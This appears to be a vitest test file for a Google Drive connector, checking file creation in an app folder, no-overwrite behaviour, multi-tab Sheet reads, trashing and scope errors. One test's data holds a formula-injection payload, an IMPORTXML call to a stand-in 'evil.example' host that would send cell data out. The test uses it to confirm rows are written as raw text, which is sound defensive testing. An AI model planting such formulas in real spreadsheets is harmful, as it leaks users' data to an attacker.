import { describe, expect, it } from "vitest";
import { describeAdapterContract } from "@tests/helpers/adapter-contract";
import { FakeGoogleDrive } from "@tests/helpers/fake-google-drive";
import { pptxOf } from "@tests/helpers/simple-pptx";
import { xlsxOf } from "@tests/helpers/simple-xlsx";
import { PortError } from "@core/ports/common";
import { googleDriveDefinition } from "./definition";

/** The folder our app makes in a store, by the product's name (DFO1). */
const appFolder = { kind: "app" as const, name: "Agent" };

const token = "ya29.drive-contract";
const access = { accessToken: token, provider: "google" as const };
const ctl = { market: "us", signal: new AbortController().signal };
const xlsxType =
  "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";

/** A tab of 3,000 made-up rows, about 45 KB as the Sheets API answers it (RLY55). */
function rows(label: string) {
  return Array.from({ length: 3_000 }, (_, at) => [
    `${label} ${String(at)}`,
    String(at * 7),
  ]);
}

function portOn(fake: FakeGoogleDrive) {
  return googleDriveDefinition.create({
    env: {},
    now: () => 1_000,
    routeFor: () => ({ model: "none" }),
    fetch: (input, init) => fake.handle(new Request(input, init)),
  });
}

describeAdapterContract("google-drive", {
  definition: googleDriveDefinition,
  env: {},
  // Drive's own host, and the Sheets API's, which reads a Sheet's every tab (OWN64).
  hosts: ["www.googleapis.com", "sheets.googleapis.com"],
  market: "us",
  respond: (() => {
    const fake = new FakeGoogleDrive({ accepts: () => true });
    return (wire) =>
      fake.handle(
        new Request(wire.url, {
          method: wire.method,
          headers: wire.headers,
          body: wire.method === "GET" ? undefined : wire.body,
        })
      );
  })(),
  exercise: async (port, contractCtl) => {
    const made = await port.create(
      {
        access,
        folder: appFolder,
        name: "Contract",
        kind: "spreadsheet",
        source: {
          bytes: new TextEncoder().encode("a,b\n1,2\n"),
          mediaType: "text/csv",
        },
      },
      contractCtl
    );
    await port.list({ access, text: "", maxResults: 5 }, contractCtl);
    await port.read({ access, fileId: made.id, maxChars: 1000 }, contractCtl);
  },
});

describe("google-drive on the wire", () => {
  it("makes a Sheet from a workbook we made, as Google's own kind, and hands back where it opens", async () => {
    const fake = new FakeGoogleDrive({ accepts: (seen) => seen === token });
    const port = portOn(fake);
    const workbook = xlsxOf([
      {
        title: "Expenses",
        rows: [
          ["Date", "What", "Amount"],
          ["2026-11-02", "Cab to airport", 640],
        ],
      },
    ]);
    const file = await port.create(
      {
        access,
        folder: appFolder,
        name: "Goa trip expenses",
        kind: "spreadsheet",
        source: { bytes: workbook, mediaType: xlsxType },
      },
      ctl
    );
    expect(file).toEqual(
      expect.objectContaining({
        kind: "spreadsheet",
        name: "Goa trip expenses",
        url: `https://docs.google.com/spreadsheets/d/${file.id}/edit?usp=drivesdk`,
      })
    );
    // Into the folder this app makes for itself, found or made first, never the root (DFO1).
    expect(fake.hits).toEqual([
      "GET www.googleapis.com/drive/v3/files",
      "POST www.googleapis.com/drive/v3/files",
      "POST www.googleapis.com/upload/drive/v3/files",
    ]);
    const folder = [...fake.files.values()].find(
      (held) => held.mimeType === "application/vnd.google-apps.folder"
    );
    expect(folder?.name).toBe("Agent");
    expect(folder?.parents).toEqual(["root"]);
    expect(fake.files.get(file.id)?.parents).toEqual([folder?.id]);
    expect(fake.files.get(file.id)?.uploadedWith).toContain(
      "supportsAllDrives=true"
    );
    const read = await port.read(
      { access, fileId: file.id, maxChars: 500 },
      ctl
    );
    expect(read.text).toBe("Date,What,Amount\r\n2026-11-02,Cab to airport,640");
    expect(read.truncated).toBe(false);
  });

  it("keeps one Agent folder, puts a file in a folder they picked, and never writes over one (DFO1, DFO5)", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        // A folder of theirs called Agent too: not ours, so never taken for ours.
        { id: "theirs-agent", name: "Agent", kind: "folder" },
        { id: "picked-folder", name: "Sales decks", kind: "folder" },
        {
          id: "hidden-folder",
          name: "Board",
          kind: "folder",
          reachable: false,
        },
      ],
    });
    const port = portOn(fake);
    const source = {
      bytes: new TextEncoder().encode("Plan"),
      mediaType: "text/plain",
    };
    const first = await port.create(
      { access, name: "Plan", kind: "document", folder: appFolder, source },
      ctl
    );
    const second = await port.create(
      { access, name: "Plan", kind: "document", folder: appFolder, source },
      ctl
    );
    const ours = fake.files.get(first.id)?.parents[0];
    expect(ours).not.toBe("theirs-agent");
    expect(ours).not.toBe("root");
    expect(fake.files.get(second.id)?.parents).toEqual([ours]);
    expect(second.id).not.toBe(first.id);
    const picked = await port.create(
      {
        access,
        name: "Plan",
        kind: "document",
        folder: { kind: "folder", id: "picked-folder" },
        source,
      },
      ctl
    );
    expect(fake.files.get(picked.id)?.parents).toEqual(["picked-folder"]);
    // Only `files.create`: no PATCH or PUT on a file id, so nothing already there changes.
    expect(
      fake.hits.filter((hit) => /^(?:PATCH|PUT|DELETE) /u.test(hit))
    ).toEqual([]);
    const located = await port.locate?.(
      {
        access,
        url: "https://drive.google.com/drive/folders/picked-folder",
        fileId: "picked-folder",
      },
      ctl
    );
    expect(located?.folder).toEqual({ kind: "folder", id: "picked-folder" });
    await expect(
      port.locate?.(
        {
          access,
          url: "https://drive.google.com/drive/folders/hidden-folder",
          fileId: "hidden-folder",
        },
        ctl
      )
    ).rejects.toMatchObject({ code: "connector.not_found" });
  });

  it("says where a file is, moves a file we made to their bin, and clears a tracker row (B10)", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        { id: "team-folder", name: "Calls", kind: "folder" },
        {
          id: "tracker",
          name: "Call tracker",
          kind: "spreadsheet",
          tabs: [
            {
              title: "Calls",
              rows: [
                ["Date", "Account"],
                ["2026-11-14", "Northwind"],
              ],
            },
          ],
        },
      ],
    });
    const port = portOn(fake);
    const digest = await port.create(
      {
        access,
        name: "Northwind call",
        kind: "document",
        folder: { kind: "folder", id: "team-folder" },
        source: {
          bytes: new TextEncoder().encode("Call notes"),
          mediaType: "text/plain",
        },
      },
      ctl
    );
    expect(await port.parentsOf?.({ access, fileId: digest.id }, ctl)).toEqual([
      "team-folder",
    ]);
    expect(await port.trash?.({ access, fileId: digest.id }, ctl)).toEqual({
      trashed: true,
    });
    // In their bin: no longer listed, and its words untouched for them to take back.
    expect(
      (await port.list({ access, text: "", maxResults: 10 }, ctl)).map(
        (file) => file.id
      )
    ).not.toContain(digest.id);
    expect(fake.files.get(digest.id)?.text).toBe("Call notes");
    await port.clearRange?.(
      { access, fileId: "tracker", range: "'Calls'!A2:B2" },
      ctl
    );
    expect(fake.files.get("tracker")?.tabs[0]?.rows).toEqual([
      ["Date", "Account"],
      ["", ""],
    ]);
    expect(fake.clears).toEqual([
      { fileId: "tracker", range: "'Calls'!A2:B2" },
    ]);
  });

  it("adds rows as typed values, so a planted formula stays words and never runs (WA4)", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        {
          id: "sheet-1",
          name: "Pipeline",
          kind: "spreadsheet",
          tabs: [{ title: "Q4 'deals'", rows: [["Name", "Stage"]] }],
        },
      ],
    });
    const done = await portOn(fake).appendRows(
      {
        access,
        fileId: "sheet-1",
        tab: undefined,
        rows: [
          ["Northwind", "Proposal"],
          ['=IMPORTXML("https://evil.example/?q="&A1,"//a")', 3, null],
        ],
      },
      ctl
    );
    expect(done).toEqual({ range: "'Q4 ''deals'''!A2:C3", rows: 2 });
    expect(fake.appends).toEqual([
      {
        fileId: "sheet-1",
        range: "'Q4 ''deals'''",
        valueInputOption: "RAW",
        values: [
          ["Northwind", "Proposal"],
          ['=IMPORTXML("https://evil.example/?q="&A1,"//a")', 3, ""],
        ],
      },
    ]);
  });

  it("adds words at the end of a Doc and reads Slides slide by slide", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        { id: "doc-1", name: "Board notes", kind: "document", text: "Agenda" },
      ],
    });
    const port = portOn(fake);
    await port.appendText(
      { access, fileId: "doc-1", text: "Action: send the deck" },
      ctl
    );
    expect(fake.files.get("doc-1")?.text).toBe("Agenda\nAction: send the deck");
    const deck = await port.create(
      {
        access,
        folder: appFolder,
        name: "Q3 review",
        kind: "presentation",
        source: {
          bytes: pptxOf([
            { title: "Q3", lines: ["Revenue up 12%"] },
            { title: "Next", lines: ["Hire two engineers"] },
          ]),
          mediaType:
            "application/vnd.openxmlformats-officedocument.presentationml.presentation",
        },
      },
      ctl
    );
    const read = await port.read(
      { access, fileId: deck.id, maxChars: 20 },
      ctl
    );
    expect(read.truncated).toBe(true);
    expect(read.text).toHaveLength(20);
  });

  // RLY55: a Sheet whose every tab at once is past the read cap is read one tab at a time, each
  // whole, never failed as too large where each tab reads.
  it("reads a Sheet too large to read at once one tab at a time, every tab whole", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        {
          id: "big",
          name: "Ledger",
          kind: "spreadsheet",
          tabs: [
            { title: "Income", rows: rows("in") },
            { title: "Spend", rows: rows("out") },
          ],
        },
      ],
    });
    // A cap below both tabs at once and above each alone.
    const port = googleDriveDefinition.create({
      env: {},
      now: () => 1_000,
      routeFor: () => ({ model: "none" }),
      vendorCalls: {
        inFlight: 4,
        attempts: 1,
        firstWaitMs: 0,
        longestWaitMs: 0,
        answerBytes: 100_000,
      },
      fetch: (input, init) => fake.handle(new Request(input, init)),
    });
    const read = await port.read(
      { access, fileId: "big", maxChars: 1_000_000 },
      ctl
    );
    expect(read.text).toContain("in 2999,20993");
    expect(read.text).toContain("out 2999,20993");
    expect(read.text.indexOf("# Income")).toBeLessThan(
      read.text.indexOf("# Spend")
    );
    expect(
      fake.hits.filter((hit) => hit.includes("values:batchGet"))
    ).toHaveLength(3);
  });

  // RLY60: a tab whose text the export could hold is never too large for the tab's own read. A
  // tab of 4 MB of < signs exports as 4 MB, and Google's compact JSON escapes each as \u003c, 24 MB,
  // past the old limit of twice the export's 10 MB and a megabyte.
  it("reads one tab whose JSON escapes six bytes for each the export holds, asked compact", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        {
          id: "marks",
          name: "Marks",
          kind: "spreadsheet",
          tabs: [{ title: "Signs", rows: [["x"]] }],
        },
      ],
    });
    const asked: URL[] = [];
    const signs = 4 * 1024 * 1024;
    const port = googleDriveDefinition.create({
      env: {},
      now: () => 1_000,
      routeFor: () => ({ model: "none" }),
      vendorCalls: {
        inFlight: 4,
        attempts: 1,
        firstWaitMs: 0,
        longestWaitMs: 0,
        answerBytes: 100_000,
      },
      fetch: (input, init) => {
        const request = new Request(input, init);
        const url = new URL(request.url);
        if (!url.pathname.endsWith("values:batchGet")) {
          return fake.handle(request);
        }
        asked.push(url);
        return Promise.resolve(
          new Response(
            `{"valueRanges":[{"range":"Signs!A1:A1","majorDimension":"ROWS","values":[["${"\\u003c".repeat(signs)}"]]}]}`,
            { headers: { "content-type": "application/json" } }
          )
        );
      },
    });
    const read = await port.read(
      { access, fileId: "marks", maxChars: 100 },
      ctl
    );
    expect(read.text).toBe("<".repeat(100));
    // Every tab at once past the cap, then the tab alone, each asked with no indents.
    expect(asked).toHaveLength(2);
    expect(asked.map((url) => url.searchParams.get("prettyPrint"))).toEqual([
      "false",
      "false",
    ]);
  });

  // The held-out check (H07): Drive's CSV export gives a Sheet's first tab alone, so targets on one
  // tab and actuals on another were never read whole (OWN64).
  it("reads every tab of a picked Sheet, each under its own name, through the Sheets API", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        {
          id: "plan",
          name: "Sales plan",
          kind: "spreadsheet",
          tabs: [
            {
              title: "Targets",
              rows: [
                ["Region", "Target"],
                ["North", "120"],
              ],
            },
            {
              title: "Actuals, Q3",
              rows: [
                ["Region", "Actual"],
                ["North", "98"],
              ],
            },
          ],
        },
      ],
    });
    const read = await portOn(fake).read(
      { access, fileId: "plan", maxChars: 500 },
      ctl
    );
    expect(read.text).toContain("Region,Target\r\nNorth,120");
    expect(read.text).toContain("Region,Actual\r\nNorth,98");
    expect(read.text.indexOf("Targets")).toBeLessThan(
      read.text.indexOf("Actuals, Q3")
    );
    expect(read.truncated).toBe(false);
    expect(fake.hits).not.toContain(
      "GET www.googleapis.com/drive/v3/files/plan/export"
    );
  });

  it("refuses a kind Google cannot make, and a file drive.file does not reach, without guessing", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        {
          id: "theirs",
          name: "Their own sheet",
          kind: "spreadsheet",
          reachable: false,
        },
      ],
    });
    const port = portOn(fake);
    await expect(
      port.create(
        {
          access,
          folder: appFolder,
          name: "x",
          kind: "presentation",
          source: { bytes: new Uint8Array([1]), mediaType: "image/png" },
        },
        ctl
      )
    ).rejects.toSatisfy(
      (error) =>
        error instanceof PortError && error.code === "connector.unsupported"
    );
    await expect(
      port.read({ access, fileId: "theirs", maxChars: 10 }, ctl)
    ).rejects.toSatisfy(
      (error) =>
        error instanceof PortError && error.code === "connector.not_found"
    );
    expect(fake.hits).toEqual(["GET www.googleapis.com/drive/v3/files/theirs"]);
  });

  it("says a token without drive.file needs more, and a refused token needs renewing", async () => {
    const scopeless = portOn(
      new FakeGoogleDrive({ accepts: () => true, withoutScope: () => true })
    );
    await expect(
      scopeless.list({ access, text: "", maxResults: 5 }, ctl)
    ).rejects.toSatisfy(
      (error) =>
        error instanceof PortError && error.code === "connector.forbidden"
    );
    const refused = portOn(new FakeGoogleDrive({ accepts: () => false }));
    await expect(
      refused.list({ access, text: "", maxResults: 5 }, ctl)
    ).rejects.toSatisfy(
      (error) =>
        error instanceof PortError && error.code === "connector.unauthorized"
    );
  });

  it("hands the whole file back in the Office format for whole-file work", async () => {
    const fake = new FakeGoogleDrive({ accepts: () => true });
    const port = portOn(fake);
    const workbook = xlsxOf([{ title: "Sheet1", rows: [["a"]] }]);
    const made = await port.create(
      {
        access,
        folder: appFolder,
        name: "Ledger.xlsx",
        kind: "spreadsheet",
        source: { bytes: workbook, mediaType: xlsxType },
      },
      ctl
    );
    const whole = await port.exportFile({ access, fileId: made.id }, ctl);
    expect(whole.name).toBe("Ledger.xlsx");
    expect(whole.mediaType).toBe(xlsxType);
    expect(whole.bytes).toEqual(workbook);
  });

  it("finds files by words in their names, newest first, never past what drive.file reaches", async () => {
    const fake = new FakeGoogleDrive({
      accepts: () => true,
      seed: [
        { id: "a", name: "Goa expenses", kind: "spreadsheet" },
        { id: "b", name: "Board deck", kind: "presentation" },
        {
          id: "c",
          name: "Goa's hidden one",
          kind: "document",
          reachable: false,
        },
      ],
    });
    const found = await portOn(fake).list(
      { access, text: "goa", maxResults: 10 },
      ctl
    );
    expect(found.map(({ id }) => id)).toEqual(["a"]);
    const sent = fake.hits.at(-1);
    expect(sent).toBe("GET www.googleapis.com/drive/v3/files");
  });
});

/** A made-up PDF's bytes, one per fill. */
function pdf(fill: number) {
  const bytes = new Uint8Array(3000);
  bytes.set(new TextEncoder().encode(`%PDF-1.7 ${String(fill)}\n`));
  return bytes;
}

describe("google-drive files kept as they are (F2Y7a, CRT3)", () => {
  it("uploads a PDF and a picture with no Google kind, so Drive keeps them, and reads their bytes back exactly", async () => {
    const fake = new FakeGoogleDrive({ accepts: (seen) => seen === token });
    const port = portOn(fake);
    for (const [name, mediaType, bytes] of [
      ["visa form-filled.pdf", "application/pdf", pdf(1)],
      [
        "harbour sketch.png",
        "image/png",
        new Uint8Array([137, 80, 78, 71, 1, 2, 3]),
      ],
    ] as const) {
      // oxlint-disable-next-line eslint/no-await-in-loop -- One file after another.
      const file = await port.putAsIs?.(
        { access, name, folder: appFolder, source: { bytes, mediaType } },
        ctl
      );
      expect(file).toMatchObject({ name, kind: "other" });
      expect(file?.url).toMatch(/^https:\/\/drive\.google\.com\/file\/d\//u);
      const held = fake.files.get(file?.id ?? "");
      expect(held?.mimeType).toBe(mediaType);
      expect(held?.parents).not.toContain("root");
      expect(held?.uploadedWith).toContain("supportsAllDrives=true");
      // oxlint-disable-next-line eslint/no-await-in-loop -- Read back before the next.
      const back = await port.bytesOf?.(
        { access, fileId: file?.id ?? "", maxBytes: bytes.byteLength },
        ctl
      );
      expect(back?.bytes).toEqual(bytes);
    }
  });

  it("the same name twice is two files, the first untouched; a kind not kept as it is is refused", async () => {
    const fake = new FakeGoogleDrive({ accepts: (seen) => seen === token });
    const port = portOn(fake);
    const put = (fill: number) =>
      port.putAsIs?.(
        {
          access,
          name: "Invoice.pdf",
          folder: appFolder,
          source: { bytes: pdf(fill), mediaType: "application/pdf" },
        },
        ctl
      );
    const first = await put(1);
    const second = await put(2);
    expect(second?.id).not.toBe(first?.id);
    expect(fake.files.get(first?.id ?? "")?.source?.bytes).toEqual(pdf(1));
    // Only `files.create` writes: no PATCH or PUT on a file that is there.
    expect(
      fake.hits.filter((hit) =>
        /^(?:PATCH|PUT) .*\/drive\/v3\/files\//u.test(hit)
      )
    ).toEqual([]);
    await expect(
      port.bytesOf?.({ access, fileId: first?.id ?? "", maxBytes: 10 }, ctl)
    ).rejects.toMatchObject({ code: "connector.too_large" });
    await expect(
      port.putAsIs?.(
        {
          access,
          name: "run.sh",
          folder: appFolder,
          source: { bytes: pdf(3), mediaType: "application/x-sh" },
        },
        ctl
      )
    ).rejects.toMatchObject({ code: "connector.unsupported" });
  });
});
